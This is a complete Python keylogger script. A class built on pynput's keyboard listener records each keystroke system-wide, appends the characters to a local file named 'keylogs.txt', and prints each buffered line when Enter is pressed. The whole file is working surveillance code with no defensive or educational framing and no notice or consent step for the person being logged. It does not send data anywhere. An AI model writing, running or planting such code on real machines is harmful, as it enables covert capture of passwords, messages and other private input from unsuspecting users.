from pynput import keyboard

class KeyLogger:
    def __init__(self, filename: str = "keylogs.txt") -> None:
        self.filename = filename
        self.current_text = ""  # Store typed characters

    @staticmethod
    def get_char(key):
        try:
            return key.char  # Get the actual character
        except AttributeError:
            return str(key)  # Special keys (e.g., Shift, Enter)

    def on_press(self, key):
        char = self.get_char(key)
        
        if char == "Key.space":  # Convert space key to actual space
            char = " "
        elif char == "Key.enter":  # Print and reset text on Enter
            print(self.current_text)  
            self.current_text = ""
            return
        elif "Key" in char:  # Ignore other special keys
            return

        self.current_text += char  # Append the typed character
        
        with open(self.filename, 'a') as logs:
            logs.write(char)

    def main(self):
        listener = keyboard.Listener(
            on_press=self.on_press
        )
        listener.start()
        listener.join()

if __name__ == '__main__':
    logger = KeyLogger()
    logger.main()
